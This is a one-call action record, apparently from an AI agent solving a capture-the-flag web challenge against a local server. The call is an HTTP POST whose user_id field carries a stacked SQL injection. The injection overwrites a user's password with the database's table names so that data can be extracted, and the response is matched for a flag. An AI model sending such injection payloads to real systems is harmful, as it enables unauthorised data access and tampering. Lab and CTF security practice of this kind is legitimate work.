# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 将sqlite_master表名写入password字段以验证UPDATE写入能力并尝试通过登录错误信息提取数据","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username=test\u0026user_id=10032' OR '1'='1'; UPDATE users SET password=(SELECT group_concat(name) FROM sqlite_master WHERE type='table') WHERE user_id=10032--\u0026password=hacked2","redirect-times":0,"regexp-match":"(flag\\{|error|SQL|syntax|dashboard)","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32804/password/test"},"identifier":"sqli_update_password_with_schema","next_movements":[{"id":"write_flag_to_password_field","op":"doing"}]}
```

